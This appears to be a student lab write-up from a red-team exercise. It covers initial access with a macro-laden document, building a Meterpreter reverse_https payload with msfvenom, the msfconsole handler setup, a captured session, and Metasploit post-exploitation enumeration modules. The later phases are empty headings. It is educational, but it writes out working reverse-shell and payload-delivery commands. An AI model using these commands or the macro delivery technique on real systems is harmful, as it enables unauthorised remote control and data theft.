# Phase 0/1: Initial Access & Payload Deployment / RAT development
For this phase, I chose to use the Malicious Document Deployment. First I created a rat using the meterpreter reverse_https module, using port 25565 as it is a high port, and is used somewhat commonly (minecraft servers) using the following command `msfvenom -p windows/x86/meterpreter/reverse_https LHOST=10.0.17.29 LPORT=25565 -f exe > rat_25565.exe﻿﻿`. Following, I setup msfconsole with the following
```
msfconsole -q
use windows/x86/meterpreter/reverse_https
set LPORT 25565
set LHOST 10.0.17.29
execute -j
```
After which i setup the malicious payload, which in this case was the malicious document. For this document, I largely used the same format as the one studied in Initial Access and Execution, in which using the defined AutoRun macro I was able to fetch the executable from the c2 server and start the rat by opening the document normally. In a real situation this could be a malicious actor adding this payload to an email with an important document to be opened.  Below is proof of execution, namely by the document requesting the payload (top section), meterpreter noticing the new session, and information about the session id.
<img width="1167" height="700" alt="image" src="https://github.com/user-attachments/assets/e61b6755-971e-47b8-8403-128c2e8663f3" />
From the provided captured output of `sessions`, the following information is given about each session
| Session ID | Name | Type | Information | Connection |
| --- | --- | --- | --- | --- |
| 4 | |         meterpreter x64/windows | DESKTOP-64LA2VE\champuser @ DESKTOP-64LA2VE | 10.0.17.29:25565 -> 10.0.17.33:49904 (10.0.17.33)|
| unique session id | name of the session if given | what kind of session this is; so in this case, lists that it's a 64bit meterpreter binary runninhg on windows | Information about the user connected to this session & hostname | information regarding the network connection (source ip:port -> destination ip:port) |
# Phase 2: Host Enumeration & Data Staging 
| module used | command issued | information gathered |
| --- | --- | --- |
| enum_logged_on_users | `run post/windows/gather/enum_logged_on_users` | gives me more information about any currently active users | 
| enum_applications | `run post/windows/gather/enum_applications` | gives me a list of all installed applications, or possible attack surfaces. | 
| enum_devices | `run post/windows/gather/enum_devices` | gives me information about the target device 
# Phase 3: Non-Standard Data Exfil
# Phase 4: Local Privilege Escalation
# Phase 5: Log Analysis & Detection Evasion Review 
